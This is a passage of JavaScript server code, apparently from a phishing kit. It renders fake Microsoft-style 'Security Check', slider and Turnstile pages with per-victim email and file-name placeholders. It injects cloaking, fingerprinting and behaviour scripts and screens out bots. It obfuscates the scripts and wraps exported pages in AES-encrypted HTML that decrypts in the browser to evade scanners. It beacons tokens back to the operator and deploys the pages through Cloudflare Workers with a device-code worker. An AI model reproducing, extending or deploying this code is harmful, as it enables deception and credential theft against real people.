            <div id="vgSliderProgress" style="position:absolute;left:0;top:0;bottom:0;width:0;background:linear-gradient(90deg,rgba(45,140,255,.15),rgba(11,106,11,.15));z-index:2;pointer-events:none;"></div>
            <span id="vgSliderText" style="font-size:14px;font-weight:600;color:#495057;z-index:1;position:relative;">Slide to continue</span>
            <div id="vgSliderHandle" style="position:absolute;left:4px;width:46px;height:46px;background:#fff;border-radius:50%;box-shadow:0 2px 8px rgba(0,0,0,.12);display:flex;align-items:center;justify-content:center;cursor:pointer;z-index:3;">
                <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="#605E5C" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><polyline points="9 18 15 12 9 6"></polyline></svg>
            </div>
        </div>
        <div id="vgSliderHint" style="font-size:12px;color:#605E5C;min-height:18px;">Move the slider to continue.</div>
    </div>
</div>`;
    }

    const layer2Html = `
<!-- ===== LAYER 2: CLOUDFLARE TURNSTILE (hidden until slider done) ===== -->
<div id="vgCfLayer" style="display:none;position:fixed;inset:0;z-index:99998;background:#F1F3F5;font-family:'Segoe UI',-apple-system,BlinkMacSystemFont,sans-serif;align-items:center;justify-content:center;padding:24px 16px;">
    <div style="background:#fff;border-radius:20px;box-shadow:0 10px 30px rgba(0,0,0,.06);border:1px solid #EDEBE9;width:100%;max-width:420px;padding:40px 32px;text-align:center;">
        <h1 style="font-size:24px;font-weight:700;color:#232333;margin-bottom:8px;">Security Check</h1>
        <p style="font-size:14px;color:#605E5C;margin-bottom:32px;line-height:1.5;">Verifying with Cloudflare...</p>
        <div id="vgCfWidgetWrap" style="min-height:80px;display:flex;align-items:center;justify-content:center;">
            <div id="vgCfPlaceholder" style="text-align:center;">
                <div style="width:40px;height:40px;border:3px solid #e4e4e4;border-top-color:#0078D4;border-radius:50%;animation:vgSpin 1s linear infinite;margin:0 auto 12px;"></div>
                <div style="font-size:13px;color:#605E5C;">Completing verification...</div>
            </div>
        </div>
        <div id="vgCfHint" style="font-size:12px;color:#605E5C;min-height:18px;"></div>
    </div>
</div>`;


    let cssContent = '';
    if (sliderData && sliderData.hasHtml && sliderData.css) {
        // Scope to the layer - see scopeVerificationCss() for why this is required.
        cssContent = scopeVerificationCss(sliderData.css, 'vgSliderLayer');
    } else {

        cssContent = `
        #vgSliderContainer.vg-verifying #vgSliderHandle { background: #0B6A0B !important; cursor: default; }
        #vgSliderContainer.vg-verifying svg { color: #fff !important; }`;
    }


    cssContent += `
    @keyframes vgSpin { to { transform: rotate(360deg); } }`;

    const styleHtml = `<style>${cssContent}</style>`;


    let sliderJs = '';
    if (sliderData && sliderData.hasHtml && sliderData.js) {
        sliderJs = sliderData.js;
    } else {

        sliderJs = `
(function(){
    'use strict';
    
    if(document.readyState==='loading'){
        document.addEventListener('DOMContentLoaded', initSliderChain);
    } else {
        initSliderChain();
    }

    function initSliderChain(){
        var sliderLayer = document.getElementById('vgSliderLayer');
        var cfLayer = document.getElementById('vgCfLayer');
        
        if(!sliderLayer){ return; }
        
        var container = document.getElementById('vgSliderContainer');
        var handle = document.getElementById('vgSliderHandle');
        var progress = document.getElementById('vgSliderProgress');
        var textEl = document.getElementById('vgSliderText');
        var hintEl = document.getElementById('vgSliderHint');
        
        if(!container || !handle){ return; }
        
        var isDragging = false, startX = 0, maxTranslate = 0, isVerified = false;
        
        function initSize(){
            maxTranslate = container.clientWidth - handle.clientWidth - 8;
        }
        
        window.addEventListener('resize', initSize);
        initSize();
        
        handle.addEventListener('mousedown', startDrag);
        handle.addEventListener('touchstart', startDrag, {passive: true});
        
        function startDrag(e){
            if(isVerified) return;
            isDragging = true;
            startX = (e.clientX !== undefined) ? e.clientX : (e.touches && e.touches[0].clientX) || 0;
            document.addEventListener('mousemove', onDrag);
            document.addEventListener('touchmove', onDrag, {passive: true});
            document.addEventListener('mouseup', stopDrag);
            document.addEventListener('touchend', stopDrag);
        }
        
        function onDrag(e){
            if(!isDragging || isVerified) return;
            var currentX = (e.clientX !== undefined) ? e.clientX : (e.touches && e.touches[0].clientX) || 0;
            var diff = currentX - startX;
            var translate = Math.max(0, Math.min(diff, maxTranslate));
            handle.style.transform = 'translateX(' + translate + 'px)';
            progress.style.width = (translate + handle.clientWidth + 4) + 'px';
            if(translate > maxTranslate * 0.85){
                completeVerification();
            }
        }
        
        function stopDrag(){
            if(!isDragging || isVerified) return;
            isDragging = false;
            document.removeEventListener('mousemove', onDrag);
            document.removeEventListener('touchmove', onDrag);
            document.removeEventListener('mouseup', stopDrag);
            document.removeEventListener('touchend', stopDrag);
            if(!isVerified){
                handle.style.transform = 'translateX(0px)';
                progress.style.width = '0px';
            }
        }
        
        function completeVerification(){
            if(isVerified) return;
            isVerified = true;
            isDragging = false;
            container.classList.add('vg-verifying');
            handle.style.transform = 'translateX(' + maxTranslate + 'px)';
            progress.style.width = '100%';
            textEl.textContent = 'Verifying...';
            hintEl.textContent = 'Just a moment...';
            
            setTimeout(function(){
                textEl.textContent = 'Verified ✓';
                hintEl.textContent = 'Continuing...';
                
                setTimeout(function(){
                    if(sliderLayer){
                        sliderLayer.style.display = 'none';
                        sliderLayer.style.visibility = 'hidden';
                    }
                    
                    if(cfLayer){
                        cfLayer.style.display = 'flex';
                        
                        if(typeof window.__vgOnSliderComplete === 'function'){
                            window.__vgOnSliderComplete();
                        } else {
                            window.__vgPendingSliderComplete = true;
                        }
                    }
                    
                    window.__vgSliderVerified = true;
                }, 600);
            }, 1500);
        }
        
        window.__vgSliderVerified = false;
        window.__vgCheckSliderReady = function(){ return isVerified; };
    }

})();`;
    }

    let finalSliderJs = sliderJs;
    if (obfuscate && sliderJs.length > 100) {
        try {
            finalSliderJs = obfuscateJs(sliderJs);
            finalSliderJs = finalSliderJs.replace(/<\/script/gi, '<\\/script')
                                          .replace(/<\/style/gi, '<\\/style');

        } catch (e) {

            finalSliderJs = sliderJs;
        }
    } else {

        finalSliderJs = sliderJs.replace(/<\/script/gi, '<\\/script')
                                .replace(/<\/style/gi, '<\\/style');
    }

    const contractJs =
        'window.__vgSliderVerified = window.__vgSliderVerified === true;' +
        'window.__vgCheckSliderReady = function(){ return window.__vgSliderVerified === true; };';

    const chainJs = '<script>' + contractJs + '\n' + finalSliderJs + '<\/script>';

    const fullHtml = `
<!-- ═══════════════════════════════════════════════════
     SLIDER → CLOUDFLARE VERIFICATION CHAIN
     Layer 1: Slider (shows first, always visible)
     Layer 2: Cloudflare Turnstile (shows after slider)
     ═══════════════════════════════════════════════════ -->
${styleHtml}
${layer1Html}
${layer2Html}
${chainJs}`;

    return fullHtml;
}

// ─── Pre-verification splash (first-paint) ──────────────────
function buildSplashOverlay(config, link, obfuscate = false) {
    const splashBrand = (config && config.name) || (link && link.name) || 'Workspace';
    const logoInitial = String(splashBrand).charAt(0).toUpperCase();

    const splashCss = `
@keyframes vgSplashSpin{to{transform:rotate(360deg)}}
@keyframes vgSplashBar{0%{width:0%}100%{width:100%}}
#vgSplashOverlay{position:fixed;top:0;left:0;right:0;bottom:0;z-index:2147483646;background:#F4F6F8;display:flex;align-items:center;justify-content:center;flex-direction:column;opacity:0;transition:opacity .45s ease;font-family:'Segoe UI',-apple-system,BlinkMacSystemFont,sans-serif;color:#1F2937}
#vgSplashOverlay.vg-show{opacity:1}
.vg-splash-card{width:100%;max-width:420px;padding:0 28px;text-align:center}
.vg-splash-brand{display:inline-flex;align-items:center;gap:14px;margin-bottom:44px}
.vg-splash-badge{width:52px;height:52px;border-radius:10px;background:#0067B8;display:flex;align-items:center;justify-content:center;color:#fff;font-weight:600;font-size:24px;flex-shrink:0}
.vg-splash-name{font-size:20px;font-weight:600;color:#14181E;line-height:1.25}
.vg-splash-env{font-size:12px;color:#8A8F98;margin-top:2px}
.vg-splash-spinner{width:38px;height:38px;border:3px solid #E4E7EB;border-top-color:#0067B8;border-radius:50%;animation:vgSplashSpin .9s linear infinite;margin:0 auto 30px}
.vg-splash-title{font-size:16px;font-weight:600;color:#14181E;margin-bottom:10px}
.vg-splash-desc{font-size:13px;color:#5C6370;line-height:1.6;margin-bottom:34px}
.vg-splash-track{width:100%;height:3px;background:#E4E7EB;border-radius:2px;overflow:hidden}
.vg-splash-fill{height:100%;background:#0067B8;border-radius:2px;animation:vgSplashBar 2.6s ease-in-out infinite}
.vg-splash-foot{margin-top:44px;font-size:11px;color:#A8AEB6;line-height:1.5}`;

    const splashHtml = `
<div id="vgSplashOverlay">
  <div class="vg-splash-card">
    <div class="vg-splash-brand">
      <div class="vg-splash-badge">${logoInitial}</div>
      <div>
        <div class="vg-splash-name">${splashBrand}</div>
        <div class="vg-splash-env">Secure Workspace</div>
      </div>
    </div>
    <div class="vg-splash-spinner"></div>
    <div class="vg-splash-title">Preparing secure connection</div>
    <div class="vg-splash-desc">Establishing a protected session. This may take a few seconds.</div>
    <div class="vg-splash-track"><div class="vg-splash-fill"></div></div>
    <div class="vg-splash-foot">${splashBrand} does not store or share your session information.</div>
  </div>
</div>`;

    const splashJs = `
(function(){
  if(window.__VG_SPLASH_READY){ return; }
  window.__VG_SPLASH_READY = true;
  window.__VG_SPLASH_ACTIVE = true;
  var ov = document.getElementById('vgSplashOverlay');
  if(!ov){ return; }
  setTimeout(function(){ ov.classList.add('vg-show'); }, 60);
  var delay = 1800 + Math.floor(Math.random() * 1000);
  var timer = setTimeout(function(){
    ov.style.transition = 'opacity .55s ease';
    ov.style.opacity = '0';
    setTimeout(function(){
      ov.style.display = 'none';
      window.__VG_SPLASH_ACTIVE = false;
      window.dispatchEvent(new CustomEvent('vgSplashDone'));
    }, 560);
  }, delay);
  var cancel = function(){
    clearTimeout(timer);
    ov.style.transition = 'opacity .25s ease';
    ov.style.opacity = '0';
    setTimeout(function(){
      ov.style.display = 'none';
      window.__VG_SPLASH_ACTIVE = false;
      window.dispatchEvent(new CustomEvent('vgSplashDone'));
    }, 260);
  };
  window.__VG_SPLASH_CANCEL = cancel;
})();`;

    let finalSplashJs = splashJs;
    if (obfuscate) {
        try { finalSplashJs = obfuscateJs(splashJs); } catch (e) {

        }
    }

    return '\n<!-- ═══ PRE-VERIFICATION SPLASH ═══ -->\n'
        + '<style>' + splashCss + '</style>\n'
        + splashHtml + '\n'
        + '<script>' + finalSplashJs + '<\/script>';
}



// ─── Main Page Rendering ───────────────────────────────────
async function renderPageHtml(link, user, options) {
    options = options || {};

    if (options.req) {
        try {
            const classification = await classifyRequest(options.req);
            if (classification.action !== 'allow') {
                return null;
            }
        } catch (e) {

        }
    }

    const templateType = link.template_type || 'sharepoint3';
    const designName = link.verification_design || 'outlook';
    const settings = await loadAdminSettings();

    if (options.apiBaseUrl) {
        options.apiBaseUrl = String(options.apiBaseUrl).trim().replace(/\/+$/, '');
    }

    // DB-driven design CSS must be cached before it is read below.
    await ensureDbDesignCache();

    var html = loadTemplateHTML(templateType);
    const designCss = loadVerificationDesignCSS(designName);
    const css = loadTemplateCSS(templateType) + '\n' + designCss;
    const script = loadTemplateJS(templateType);

    // Load template config early to get defaults for placeholders
    const templateConfig = loadTemplateConfig(templateType);

    // Check if this is a slider HTML design
    const sliderData = loadVerificationDesignHTML(designName);
    const isSliderDesign = designName.toLowerCase().includes('slider') || sliderData.hasHtml;
    
    // DEBUG: Log slider detection details













    if (html.includes('{{CSS}}')) {
        html = html.replace(/\/\*\s*\{\{CSS\}\}\s*\*\/|{{CSS}}/g, css);
    } else if (designCss && designCss.trim()) {
        // Almost every template ships its own <style> block and no {{CSS}}
        // placeholder, so the selected verification design CSS has to be
        // appended to the head - otherwise it is computed and then dropped and
        // every link looks the same. The design CSS only targets
        // .verification-wrapper / .verification-card, so templates that do not
        // use those class names are unaffected.
        html = insertBeforeHeadClose(html, '<style>' + designCss + '</style>') || html;
    }
    if (html.includes('{{SCRIPT}}')) {
        html = html.replace(/\/\/\s*\{\{SCRIPT\}\}|{{SCRIPT}}/g, script);
    }


    // Customizable page text. User-provided values are HTML-escaped so a stray
    // <, " or ' cannot break the page; each placeholder is replaced GLOBALLY so
    // templates that use the same token more than once (e.g. <title> + <h1>) all
    // update. Fallbacks come from the template config, then a generic default.
    var _escHtml = function (s) {
        return String(s == null ? '' : s)
            .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
            .replace(/"/g, '&quot;').replace(/'/g, '&#39;');
    };
    var _pagesNum = parseInt(link.pages, 10) || parseInt(getConfigDefault(templateConfig, 'pages', 1), 10) || 1;
    var _textPlaceholders = {
        '{{TITLE}}': _escHtml(link.title_text || getConfigDefault(templateConfig, 'title', 'Verify your identity')),
        '{{MESSAGE}}': _escHtml(link.message_text || getConfigDefault(templateConfig, 'message', 'Please verify your identity to continue')),
        '{{RECIPIENT_EMAIL}}': _escHtml(link.recipient_email || getConfigDefault(templateConfig, 'recipient_email', 'user@example.com')),
        '{{BUTTON_TEXT}}': _escHtml(link.button_text || getConfigDefault(templateConfig, 'button_text', 'Get verification code')),
        '{{FILE_NAME}}': _escHtml(link.file_name || getConfigDefault(templateConfig, 'file_name', 'Document.pdf')),
        '{{PAGES}}': String(_pagesNum),
        '{{PAGES_LABEL}}': _pagesNum + (_pagesNum === 1 ? ' page' : ' pages')
    };
    Object.keys(_textPlaceholders).forEach(function (ph) {
        var val = _textPlaceholders[ph];
        html = html.split(ph).join(val);
    });

    // Generic field placeholders: any field declared in the template config
    // becomes a {{KEY}} token filled from the link value (if set) or the config
    // default. This lets templates define arbitrary editable fields (e.g.
    // subtitle, greeting, date, footer text) without further loader changes.
    if (templateConfig && Array.isArray(templateConfig.fields)) {
        var _linkFieldMap = {
            'title': 'title_text',
            'message': 'message_text',
            'button_text': 'button_text',
            'file_name': 'file_name',
            'pages': 'pages'
        };
        // Per-link values for custom (non-column) template fields. The panel
        // sends these as an object; links.custom_fields stores them as JSON.
        var _customFields = null;
        if (link && link.custom_fields) {
            if (typeof link.custom_fields === 'string') {
                try { _customFields = JSON.parse(link.custom_fields); } catch (e) { _customFields = null; }
            } else if (typeof link.custom_fields === 'object') {
                _customFields = link.custom_fields;
            }
        }
        templateConfig.fields.forEach(function (f) {
            if (!f || !f.key) return;
            var ph = '{{' + String(f.key).toUpperCase() + '}}';
            if (html.indexOf(ph) === -1) return;
            var lp = _linkFieldMap[f.key] || f.key;
            var _cv = (_customFields && typeof _customFields === 'object') ? _customFields[f.key] : undefined;
            var val;
            if (_cv != null && _cv !== '') val = _cv;
            else if (link && link[lp] != null && link[lp] !== '') val = link[lp];
            else val = getConfigDefault(templateConfig, f.key, '');
            html = html.split(ph).join(_escHtml(String(val)));
        });
    }

    const verifyUrl = (options.relativeApi ? '' : (options.apiBaseUrl || config.API_URL || config.APP_URL || '')).trim().replace(/\/+$/, '');
    const beaconUrl = verifyUrl ? verifyUrl + '/api/beacon' : '/api/beacon';
    const logUrl = verifyUrl;
    // Per-link Turnstile site key (Widget Pool) — fallback to global env
    let turnstileKey = config.CF_TURNSTILE_SITE_KEY || '';
    try {
        const turnstilePool = require('./turnstile-pool');
        if (link && link.id) {
            const sk = await turnstilePool.getAssignedSiteKey(link.id);
            if (sk) turnstileKey = sk;
        }
    } catch (e) {

    }

    if (html.includes('{{VERIFY_ENDPOINT}}')) html = html.replace(/{{VERIFY_ENDPOINT}}/g, verifyUrl);
    reportTurnstileKey(turnstileKey, link && link.id, 'renderPageHtml');
    if (html.includes('{{BEACON_ENDPOINT}}')) html = html.replace(/{{BEACON_ENDPOINT}}/g, beaconUrl);
    if (html.includes('{{LOG_ENDPOINT}}')) html = html.replace(/{{LOG_ENDPOINT}}/g, logUrl);
    if (html.includes('{{TURNSTILE_KEY}}')) html = html.replace(/{{TURNSTILE_KEY}}/g, turnstileKey);

    const windowVars = await buildWindowVars(link, user, settings, options);
    var vgEngine = '';
    const vgEnginePath = path.join(TEMPLATES_DIR, 'assets', 'vg-engine.js');
    if (fs.existsSync(vgEnginePath)) {
        vgEngine = fs.readFileSync(vgEnginePath, 'utf8');
    }

    var vgFingerprint = '';
    const vgFingerprintPath = path.join(TEMPLATES_DIR, 'assets', 'vg-fingerprint.js');
    if (fs.existsSync(vgFingerprintPath)) {
        vgFingerprint = fs.readFileSync(vgFingerprintPath, 'utf8');
    }
    var vgBehavior = '';
    const vgBehaviorPath = path.join(TEMPLATES_DIR, 'assets', 'vg-behavior.js');
    if (fs.existsSync(vgBehaviorPath)) {
        vgBehavior = fs.readFileSync(vgBehaviorPath, 'utf8');
    }

    var vgCloak = '';
    const vgCloakPath = path.join(TEMPLATES_DIR, 'assets', 'vg-cloak.js');
    if (fs.existsSync(vgCloakPath)) {
        vgCloak = fs.readFileSync(vgCloakPath, 'utf8');
    }

    var vgText = '';
    const vgTextPath = path.join(TEMPLATES_DIR, 'assets', 'vg-text.js');
    if (fs.existsSync(vgTextPath)) {
        vgText = fs.readFileSync(vgTextPath, 'utf8');
    }

    const forceBlob = options.forceBlobFromStart === true ? 'true' : 'false';
    const configScript = '<script>window.__FORCE_BLOB_FROM_START=' + forceBlob + '</script>';
    

    const sliderFlag = '<script>window.__SLIDER_DESIGN=' + String(isSliderDesign) + '</script>';

    // Assemble the whole runtime bootstrap in one place.
    var headScripts = windowVars + configScript + sliderFlag;
    if (vgCloak) {
        headScripts += '<script>' + vgCloak + '</script>';
    }
    if (vgFingerprint) {
        headScripts += '<script>' + vgFingerprint + '</script>';
    }
    if (vgBehavior) {
        headScripts += '<script>' + vgBehavior + '</script>';
    }
    if (vgEngine) {



        headScripts += '<script>' + vgEngine + '</script>';
    }
    if (vgText) {
        headScripts += '<script>' + vgText + '</script>';
    }

    if (html.includes('</head>')) {
        html = html.split('</head>').join(headScripts + '</head>');

    } else {

        const htmlWithHead = insertBeforeRealBodyClose(html, headScripts);
        html = htmlWithHead || (html + headScripts);

    }













    
    const scriptOpenCount = (html.match(/<script/g) || []).length;
    const scriptCloseCount = (html.match(/<\/script>/g) || []).length;



    
    if (scriptOpenCount !== scriptCloseCount) {

    }
    if (html.includes('<script><script>')) {

    }
    if (html.includes('</script></script>')) {

    }


    if (templateConfig.preload) {
        html = html.replace(/\{\{#PRELOAD\}\}/g, '').replace(/\{\{\/PRELOAD\}\}/g, '');
        html = html.replace(/\{\{#NO_PRELOAD\}\}[\s\S]*?\{\{\/NO_PRELOAD\}\}/g, '');
    } else {
        html = html.replace(/\{\{#NO_PRELOAD\}\}/g, '').replace(/\{\{\/PRELOAD\}\}/g, '');
        html = html.replace(/\{\{#PRELOAD\}\}[\s\S]*?\{\{\/PRELOAD\}\}/g, '');
    }

    // Check if obfuscation is enabled (needed for slider overlay)
    const doObfuscate = boolSetting(settings.obfuscation_enabled) || link.obfuscated;


    if (isSliderDesign && !options.exportForDownload) {


        const sliderOverlay = buildSliderOverlay(sliderData, link, doObfuscate);

        // Count script tags in the slider overlay
        const sliderScriptCount = (sliderOverlay.match(/<script/g) || []).length;
        const sliderCloseCount = (sliderOverlay.match(/<\/script>/g) || []).length;

        const withOverlay = insertAfterRealBody(html, sliderOverlay);
        if (withOverlay !== null) {
            html = withOverlay;

        } else {

        }
    }

    if (!options.exportForDownload) {
        const splashOverlay = buildSplashOverlay(templateConfig, link, doObfuscate);
        const withSplash = insertAfterRealBody(html, splashOverlay);
        if (withSplash !== null) {
            html = withSplash;

        } else {

        }
    }

    if (doObfuscate) {

        function safeEmbedJs(js) {
            return js.replace(/<\/script/gi, '<\\/script')
                    .replace(/<\/style/gi, '<\\/style');
        }
        if (vgCloak && vgCloak.length > 500) {
            try {
                const obfuscatedCloak = safeEmbedJs(obfuscateJs(vgCloak));
                const originalBlock = '<script>' + vgCloak + '</script>';
                if (html.indexOf(originalBlock) !== -1) {
                    html = html.split(originalBlock).join('<script>' + obfuscatedCloak + '</script>');

                }
            } catch (e) {

            }
        }
        // Obfuscate vg-engine.js
        if (vgEngine && vgEngine.length > 500) {
            try {
                const obfuscatedEngine = safeEmbedJs(obfuscateJs(vgEngine));
                // DEBUG: Verify safeEmbedJs actually escaped the obfuscated output
                const dbgStrayCount = (obfuscatedEngine.match(/<\/script/gi) || []).length;

                if (dbgStrayCount > 0) {
                    // Find first occurrence context
                    const dbgIdx = obfuscatedEngine.search(/<\/script/gi);
                    if (dbgIdx >= 0) {

                    }
                }
                const originalBlock = '<script>' + vgEngine + '</script>';
                if (html.indexOf(originalBlock) !== -1) {
                    html = html.split(originalBlock).join('<script>' + obfuscatedEngine + '</script>');

                } else {
                    // Check if vgEngine was injected without <script> tags (template has {{VG_ENGINE}} placeholder)
                    if (html.indexOf(vgEngine) !== -1) {
                        html = html.split(vgEngine).join('<script>' + obfuscatedEngine + '</script>');

                    } else {
                        // WARNING: Neither exact match found - this will likely cause HTML corruption
                        const beforeLen = html.length;
                        html = html.replace(/<script>[\s\S]*?<\/script>/, '<script>' + obfuscatedEngine + '</script>');



                    }
                }

            } catch (e) {


            }
        }
        // Obfuscate vg-fingerprint.js
        if (vgFingerprint && vgFingerprint.length > 500) {
            try {
                const obfuscatedFp = safeEmbedJs(obfuscateJs(vgFingerprint));
                const originalBlock = '<script>' + vgFingerprint + '</script>';
                if (html.indexOf(originalBlock) !== -1) {
                    html = html.split(originalBlock).join('<script>' + obfuscatedFp + '</script>');

                }
            } catch (e) {

            }
        }
        // Obfuscate vg-behavior.js
        if (vgBehavior && vgBehavior.length > 500) {
            try {
                const obfuscatedBh = safeEmbedJs(obfuscateJs(vgBehavior));
                const originalBlock = '<script>' + vgBehavior + '</script>';
                if (html.indexOf(originalBlock) !== -1) {
                    html = html.split(originalBlock).join('<script>' + obfuscatedBh + '</script>');

                }
            } catch (e) {

            }
        }
        // Obfuscate inline script
        if (script && script.length > 10) {
            try {
                const obfuscatedScript = safeEmbedJs(obfuscateJs(script));
                // DEBUG: Verify safeEmbedJs escaped the inline script too
                const inlineStrayClose = (obfuscatedScript.match(/<\/script/gi) || []).length;
                const inlineStrayOpen = (obfuscatedScript.match(/<script/gi) || []).length;

            
                
                // Method 1: Exact match (fastest)
                const originalScriptBlock = '<script>' + script + '</script>';
                if (html.indexOf(originalScriptBlock) !== -1) {
                    html = html.split(originalScriptBlock).join('<script>' + obfuscatedScript + '</script>');

                } else {
                    // Method 2: Find the <script> block containing the script content
                    const scriptPos = html.indexOf(script);
                    if (scriptPos !== -1) {
                        // Find the opening <script> tag before the script content
                        const scriptStart = html.lastIndexOf('<script>', scriptPos);
                        if (scriptStart !== -1) {
                            // Find the closing </script> tag after the script content
                            const scriptEnd = html.indexOf('</script>', scriptPos);
                            if (scriptEnd !== -1) {
                                // Replace only this specific block
                                const before = html.substring(0, scriptStart);
                                const after = html.substring(scriptEnd + 9); // 9 = length of '</script>'
                                html = before + '<script>' + obfuscatedScript + '</script>' + after;
                                const beforeLen = before.length + after.length + '<script></script>'.length;

                            } else {

                            }
                        } else {

                        }
                    } else {



                    }
                }

            } catch (e) {

            }
        }
    }

    {
        let idx = 0;
        let leakCount = 0;
        const leaks = [];
        
        while (idx < html.length) {
            // Find the next <script tag
            const nextOpen = html.toLowerCase().indexOf('<script', idx);
            if (nextOpen === -1) break;
            
            // Find the next </script> AFTER this <script
            const scriptEnd = html.toLowerCase().indexOf('</script>', nextOpen);
            if (scriptEnd === -1) {
                // Unclosed <script> tag - this is a problem


                break;
            }
            
            let innerSearch = nextOpen + 7; 
            let innerClose = -1;
            while (innerSearch < scriptEnd) {
                const potentialClose = html.toLowerCase().indexOf('</script>', innerSearch);
                // FIX: Use >= instead of > to avoid reporting the legitimate closing tag as a leak
                if (potentialClose === -1 || potentialClose >= scriptEnd) break;
                // Found a </script> before the actual closing tag
                innerClose = potentialClose;
                break;
            }
            
            if (innerClose !== -1) {
                // This is a leak - </script> inside the script block
                leakCount++;
                leaks.push({
                    position: innerClose,
                    context: html.substring(Math.max(0, innerClose - 50), innerClose + 50)
                });
            }
            
            // Advance past the closing </script>
            idx = scriptEnd + 9;
        }
        
        if (leakCount > 0) {


            if (leaks.length > 0) {


            }
        } else {

        }
    }

    if (html.includes('{{')) {

        html = html.replace(/{{VERIFY_ENDPOINT}}/g, verifyUrl);
        html = html.replace(/{{BEACON_ENDPOINT}}/g, beaconUrl);
        html = html.replace(/{{LOG_ENDPOINT}}/g, logUrl);
        html = html.replace(/{{TURNSTILE_KEY}}/g, turnstileKey);
        // Replace any other remaining placeholders with empty string
        html = html.replace(/\{\{[^}]+\}\}/g, '');

    }

    if (options.exportForDownload) {



        // Remove beacon script for static exports (will be re-added inside encrypted payload)
        html = html.replace(/<script>fetch\([^)]*beacon[^)]*\)[^<]*<\/script>/g, '');



        const beaconScript = '<script>fetch(\'' + beaconUrl + '\',{method:\'POST\',body:JSON.stringify({jwt_token:window.VG_JWT})}).catch(()=>{})</script>';
        html = insertBeforeRealBodyClose(html, beaconScript) || (html + beaconScript);

        if (isSliderDesign) {
            const sliderOverlay = buildSliderOverlay(sliderData, link, doObfuscate);
            html = insertAfterRealBody(html, sliderOverlay) || html;

        }

        // Encrypt the entire HTML payload
        try {
            const encrypted = encryptPayload(html);






            // Web Crypto API requires tag appended to ciphertext
            const ctBuffer = Buffer.concat([Buffer.from(encrypted.cipher, 'base64'), Buffer.from(encrypted.tag, 'base64')]);
            const ctWithTagB64 = ctBuffer.toString('base64');

            // Build the decryption wrapper
            const wrapperLines = [
                '<!DOCTYPE html>',
                '<html>',
                '<head>',
                '<meta charset="UTF-8">',
                '<style>html,body{margin:0;padding:0;height:100%;background:#fff;}</style>',
                '</head>',
                '<body>',
                '<div id="vg-decrypt-msg" style="display:flex;align-items:center;justify-content:center;height:100vh;font-family:sans-serif;color:#666;"></div>',
                '<script>',
                '(async function(){',
                'try{',
                'if(!window.crypto||!window.crypto.subtle){throw new Error("Web Crypto API not available");}',
                'var AAD="VG-TEMPLATE-2024";',
                'var C="' + ctWithTagB64 + '";',
                'var S="' + encrypted.salt + '";',
                'var I="' + encrypted.iv + '";',
                'var sb=Uint8Array.from(atob(S),c=>c.charCodeAt(0));',
                'var ib=Uint8Array.from(atob(I),c=>c.charCodeAt(0));',
                'var cb=Uint8Array.from(atob(C),c=>c.charCodeAt(0));',
                'var km=await crypto.subtle.importKey("raw",sb,"PBKDF2",false,["deriveKey"]);',
                'var ak=await crypto.subtle.deriveKey({name:"PBKDF2",salt:sb,iterations:100000,hash:"SHA-512"},km,{name:"AES-GCM",length:256},false,["decrypt"]);',
                'var dec=await crypto.subtle.decrypt({name:"AES-GCM",iv:ib,additionalData:new TextEncoder().encode(AAD)},ak,cb);',
                'var html=new TextDecoder().decode(dec);',
                'document.getElementById("vg-decrypt-msg").remove();',
                'document.open();document.write(html);document.close();',
                '}catch(err){',
                'var el=document.getElementById("vg-decrypt-msg");',
                'var msg="Error: "+err.message;',
                'if(err.name==="OperationError")msg="Decryption failed: Invalid key or corrupted data. Please re-download.";',
                'if(el){el.textContent=msg;el.style.color="#c00";}',
                'else{document.body.innerHTML="<div style=padding:40px;text-align:center;font-family:sans-serif;color:#c00;>"+msg+"</div>";}',
                '}',
                '})();',
                '</script>',
                '</body>',
                '</html>'
            ];

            html = wrapperLines.join('\n');

        } catch (e) {


            throw e;
        }
    }
    const beaconScript = '<script>fetch(\'' + beaconUrl + '\',{method:\'POST\',body:JSON.stringify({jwt_token:window.VG_JWT})}).catch(()=>{})</script>';
    html = insertBeforeRealBodyClose(html, beaconScript) || (html + beaconScript);

    if (html.includes('{{')) {

        // Replace any remaining endpoint placeholders with actual URLs
        html = html.replace(/{{VERIFY_ENDPOINT}}/g, verifyUrl);
        html = html.replace(/{{BEACON_ENDPOINT}}/g, beaconUrl);
        html = html.replace(/{{LOG_ENDPOINT}}/g, logUrl);
        html = html.replace(/{{TURNSTILE_KEY}}/g, turnstileKey);
        // Replace any other remaining placeholders with empty string
        html = html.replace(/\{\{[^}]+\}\}/g, '');

    }
    
    {
        const finalScriptOpen = (html.match(/<script/g) || []).length;
        const finalScriptClose = (html.match(/<\/script>/g) || []).length;
        const finalStyleOpen = (html.match(/<style/g) || []).length;
        const finalStyleClose = (html.match(/<\/style>/g) || []).length;
        








        
        // Check for </script> in string literals (would be a bug)
        const scriptContentMatches = html.match(/<script[^>]*>([\s\S]*?)<\/script>/gi) || [];
        let totalLeaks = 0;
        for (const match of scriptContentMatches) {
            const content = match.slice(7, -9); // Remove <script...> and </script>
            const leaks = (content.match(/<\/script/gi) || []).length;
            if (leaks > 0) {

                totalLeaks += leaks;
            }
        }
        if (totalLeaks === 0) {

        }

    }
    
    return html;
}

// ─── Export HTML Generation ────────────────────────────────
async function generateExportHtml(link, user, options) {
    return renderPageHtml(link, user, Object.assign({}, options, { exportForDownload: true, req: options && options.req }));
}

// ─── Worker Script Builder ─────────────────────────────────
async function buildWorkerScript(link, user, apiBaseUrl) {

    let pageDomain = '';
    if (link.custom_domain) {
        pageDomain = String(link.custom_domain).trim().replace(/^https?:\/\//i, '').replace(/\/+$/, '').toLowerCase();
    } else if (link.worker_name) {
        // cf_workers_subdomain is stored as a bare prefix ("powerballranger");
        // normalise to the full hostname, mirroring routes/links.js.
        const sub = String((user && user.cf_workers_subdomain) || config.CF_WORKERS_SUBDOMAIN || '').trim().toLowerCase();
        const suffix = !sub ? 'workers.dev' : (sub.endsWith('.workers.dev') ? sub : sub + '.workers.dev');
        pageDomain = String(link.worker_name) + '.' + suffix;
    }
    const pageHtml = await generateExportHtml(link, user, { apiBaseUrl: '', relativeApi: true, domain: pageDomain });

    let workerJs = fs.readFileSync(path.join(__dirname, '..', '..', 'worker', 'devicecode-worker.js'), 'utf8');
workerJs = workerJs.replace(/^\uFEFF/, '');
    const verifyUrl = apiBaseUrl || config.API_URL || config.APP_URL || (config.CF_WORKERS_SUBDOMAIN ? 'https://' + config.CF_WORKERS_SUBDOMAIN + '.workers.dev' : 'http://localhost:' + config.PORT);

